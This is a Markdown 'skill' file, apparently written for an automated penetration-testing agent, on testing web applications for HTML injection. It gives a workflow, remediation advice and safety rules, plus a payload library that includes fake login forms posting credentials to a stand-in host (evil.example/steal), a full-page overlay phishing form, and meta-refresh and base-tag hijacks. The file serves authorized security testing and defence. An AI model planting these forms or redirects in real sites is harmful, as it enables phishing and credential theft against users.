---
skill: html-injection
name: HTML Injection Testing
version: 1.0.0
category: injection
severity: medium
owasp: [A03:2021]
cwe: [CWE-79, CWE-80]
tags: [vapt, injection, html, client-side]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# HTML Injection

## Purpose
Detect injection of arbitrary HTML markup (not necessarily script) into a
response — enabling content spoofing, phishing, UI redress, form hijacking,
and sometimes XSS if scripts are also allowed.

## When to Use
- Parameters reflected in HTML body or attributes.
- Email templates rendering user input.
- PDF generation from HTML.
- Error pages, 404 pages, redirect pages.
- Rich-text fields where scripts are stripped but HTML survives.
- Any endpoint where `<b>`, `<img>`, `<a>` tags appear unencoded.

## Preconditions & Signals
- Response `Content-Type: text/html`.
- User input appears unencoded in the response.
- Script tags stripped but other tags allowed (HTML injection still works).
- Email/PDF preview rendering user content.

## Agent Workflow
1. **Identify reflection** — find params reflected in HTML.
2. **Baseline** — send a unique marker, locate in response.
3. **Tag probe** — inject harmless tags (`<b>`, `<i>`, `<u>`, `<h1>`),
   confirm they render as HTML, not text.
4. **Attribute probe** — inject `"><b>x</b>` to break out of attributes.
5. **Form / link injection** — inject `<a href="https://evil.example">`,
   `<form action="https://evil.example">`, `<iframe>`, `<img>`.
6. **Chain to XSS** — if `<script>` or event handlers are allowed, escalate
   to Reflected/Stored XSS and cross-reference.
7. **Phishing PoC** — build a spoofed login form inside the injected HTML.
8. **Evidence** — request/response, rendered HTML, screenshot, phishing PoC.

## Payload Library

**Basic tag injection**
```html
<b>injected</b>
<i>injected</i>
<h1>injected</h1>
<u>injected</u>
<marquee>injected</marquee>
```

**Attribute break-out**
```
"><b>injected</b>
'><b>injected</b>
" autofocus onfocus="alert(1)
```

**Link injection (phishing)**
```html
<a href="https://evil.example/login">Click here to verify your account</a>
```

**Form injection (phishing)**
```html
<form action="https://evil.example/steal" method="POST">
  <input name="username" placeholder="Username">
  <input name="password" type="password" placeholder="Password">
  <button type="submit">Login</button>
</form>
```

**Iframe injection**
```html
<iframe src="https://evil.example" width="100%" height="500"></iframe>
```

**Image injection (tracking / defacement)**
```html
<img src="https://evil.example/pixel.png">
<img src="https://COLLAB/pixel">
```

**Content spoofing**
```html
<h1>Your session has expired</h1>
<p>Please <a href="https://evil.example">log in again</a>.</p>
```

**Meta refresh**
```html
<meta http-equiv="refresh" content="0;url=https://evil.example">
```

**Base tag hijack**
```html
<base href="https://evil.example/">
```

**CSS-based defacement**
```html
<style>body{background:url(https://COLLAB/bg)}</style>
```

**Full-page overlay (clickjacking)**
```html
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#fff;z-index:9999">
  <h1>Session expired</h1>
  <form action="https://evil.example/steal" method="POST">
    <input name="username"><input name="password" type="password">
    <button>Login</button>
  </form>
</div>
```

**Markdown-based HTML injection**
```
<b>bold</b>
[click](https://evil.example)
![img](https://evil.example/pixel.png)
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Injected tag renders as HTML | HTML injection confirmed |
| Injected form renders and submits | Phishing vector confirmed |
| Injected link clickable | Confirmed |
| `<script>` executes | Escalate to XSS |
| Tags encoded as text | Not HTML injection |

## False Positives
- Tags HTML-encoded (`&lt;b&gt;`).
- Content-Type is JSON, not HTML.
- Sanitizer strips all tags.
- Payload rendered in a sandboxed iframe with no escape.

## Tooling
`Burp Suite` (Repeater), `Playwright`/`Puppeteer` (render validation),
`dalfox`, `nuclei -t xss` (HTML subset), `interactsh-client` (tracking pixels).

## Reporting
Endpoint, parameter, payload, rendered HTML evidence, phishing PoC
screenshot, impact (content spoofing, phishing, defacement, possible XSS),
CVSS.

## Remediation
- Context-aware output encoding (HTML entity encoding).
- Allowlist-sanitise HTML (DOMPurify with `ALLOWED_TAGS`).
- CSP with `script-src 'self'` (defence-in-depth).
- `Content-Type: text/plain` for non-HTML responses.
- Email templates: encode user data; use `Content-Security-Policy` for
  email where supported.

## Safety & Rules
- Authorized scope only.
- Do not use injected forms to collect real credentials.
- Use a canary/tracking pixel with a collaborator, not real user data.
- Do not deface pages for real users.
- Clean up stored HTML after testing.
- Log every request.

## References
- OWASP: "Cross Site Scripting Prevention Cheat Sheet"
- CWE-79 / CWE-80
- PortSwigger: "HTML injection"